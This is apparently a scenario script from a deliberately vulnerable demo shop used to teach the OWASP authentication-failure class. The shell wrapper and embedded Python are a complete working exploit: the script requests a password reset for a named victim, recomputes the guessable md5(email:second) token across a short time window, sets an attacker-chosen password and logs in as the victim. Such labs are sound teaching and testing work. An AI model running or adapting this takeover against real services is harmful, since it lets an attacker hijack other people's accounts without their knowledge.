#!/bin/sh
# Scenario 09 - A07 Authentication Failures: guessable password-reset token.
#
# The reset token is md5(email + current second), not a random value. An
# attacker who triggers the reset knows both inputs, so they recompute the token
# within a few seconds, set a new password and take the account over - without
# ever seeing the victim's email. Targets only this demo shop.
#
# Usage: scenarios/09_reset_token.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"
VICTIM="clara@example.org"
echo "Target: $BASE"
echo "Victim: $VICTIM (whose password we do not know)"
echo

python3 -I - "$BASE" "$VICTIM" <<'PY'
import hashlib, json, sys, time
import http.client
from urllib.parse import urlsplit

u = urlsplit(sys.argv[1])
host, port = u.hostname, u.port or 80
victim = sys.argv[2]
new_password = "attacker-chosen-9"

def post(path, payload, cookie=None):
    conn = http.client.HTTPConnection(host, port, timeout=10)
    headers = {"Content-Type": "application/json"}
    if cookie:
        headers["Cookie"] = cookie
    try:
        conn.request("POST", path, json.dumps(payload), headers)
        r = conn.getresponse()
        body = r.read()
        set_cookie = r.getheader("Set-Cookie")
    finally:
        conn.close()
    return r.status, json.loads(body) if body else {}, set_cookie

print("1) Trigger a reset for the victim and note the time:")
before = int(time.time())
post("/api/password-reset/request", {"email": victim})
after = int(time.time())
print("   requested; token was generated at second %d (give or take)." % before)

print("2) Recompute md5(email + second) for a few seconds around now:")
for second in range(before - 1, after + 2):
    token = hashlib.md5(("%s:%d" % (victim, second)).encode()).hexdigest()
    status, body, _ = post("/api/password-reset/confirm", {"token": token, "password": new_password})
    mark = "accepted" if body.get("status") == "changed" else "rejected"
    print("   %d -> %s  (%s)" % (second, token, mark))
    if body.get("status") == "changed":
        break
else:
    print("   no token matched; widen the window and retry.")
    sys.exit(1)

print("3) Log in as the victim with our chosen password:")
status, body, cookie = post("/api/login", {"email": victim, "password": new_password})
conn = http.client.HTTPConnection(host, port, timeout=10)
conn.request("GET", "/api/me", headers={"Cookie": cookie.split(";")[0]})
name = json.loads(conn.getresponse().read())["user"]["name"]
conn.close()
print("   logged in as %s. Account taken over." % name)
PY
echo
echo "Done. See docs/scenarios/09-reset-token.en.md for how this would be fixed."
